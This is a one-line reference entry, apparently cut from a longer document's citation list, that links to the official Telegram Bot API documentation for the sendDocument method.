- [18] [Telegram Bot API – sendDocument](https://core.telegram.org/bots/api#senddocument)
